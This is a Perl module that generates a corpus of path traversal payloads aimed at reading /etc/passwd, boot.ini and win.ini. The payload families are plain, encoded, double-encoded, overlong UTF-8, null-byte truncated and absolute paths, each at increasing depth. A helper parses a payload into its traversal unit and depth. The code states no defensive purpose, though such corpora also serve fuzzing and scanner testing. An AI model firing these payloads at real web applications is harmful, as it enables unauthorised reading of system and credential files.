package Traverse::Sequences;
use strict;
use warnings;

use Exporter qw(import);
our @EXPORT_OK = qw(corpus families probes traversal_units split_prefix);

my @families = qw(unix windows encoded double overlong null absolute);

my @probes = (
    '/etc/passwd',
    '/etc/hosts',
    'c:\\windows\\win.ini',
    'boot.ini',
);

my @encoded_units = (
    ['..%2f',     'etc/passwd'],
    ['..%5c',     'boot.ini'],
    ['%2e%2e%2f', 'etc/passwd'],
    ['....//',    'etc/passwd'],
    ['..;/',      'etc/passwd'],
);

my @units = (
    '../',
    '..\\',
    '..%2f',
    '..%5c',
    '%2e%2e%2f',
    '%252e%252e%252f',
    '....//',
    '..;/',
    '%c0%ae%c0%ae/',
);

sub families { return @families }

sub probes { return @probes }

sub traversal_units { return @units }

sub corpus {
    my ($depth) = @_;
    $depth //= 6;
    die "depth must be a positive integer\n" if $depth !~ /^\d+$/ || $depth < 1;
    my @out;
    for my $d (1 .. $depth) {
        push @out, { family => 'unix', sequence => ('../' x $d) . 'etc/passwd' };
    }
    for my $d (1 .. $depth) {
        push @out, { family => 'windows', sequence => ('..\\' x $d) . 'boot.ini' };
    }
    for my $d (1 .. $depth) {
        for my $pair (@encoded_units) {
            push @out, { family => 'encoded', sequence => ($pair->[0] x $d) . $pair->[1] };
        }
    }
    for my $d (1 .. $depth) {
        push @out, { family => 'double', sequence => ('%252e%252e%252f' x $d) . 'etc/passwd' };
    }
    for my $d (1 .. $depth) {
        push @out, { family => 'overlong', sequence => ('%c0%ae%c0%ae/' x $d) . 'etc/passwd' };
    }
    for my $d (1 .. $depth) {
        push @out, { family => 'null', sequence => ('../' x $d) . 'etc/passwd%00.php' };
        push @out, { family => 'null', sequence => ('../' x $d) . 'etc/passwd%00.jpg' };
    }
    for my $probe (@probes) {
        push @out, { family => 'absolute', sequence => $probe };
    }
    return @out;
}

sub split_prefix {
    my ($payload) = @_;
    for my $unit (sort { length($b) <=> length($a) } @units) {
        my $lit = quotemeta $unit;
        if ($payload =~ /^((?:$lit)+)(.*)$/s) {
            my $levels = length($1) / length($unit);
            return ($unit, $levels, $2);
        }
    }
    return ('../', 0, $payload);
}

1;
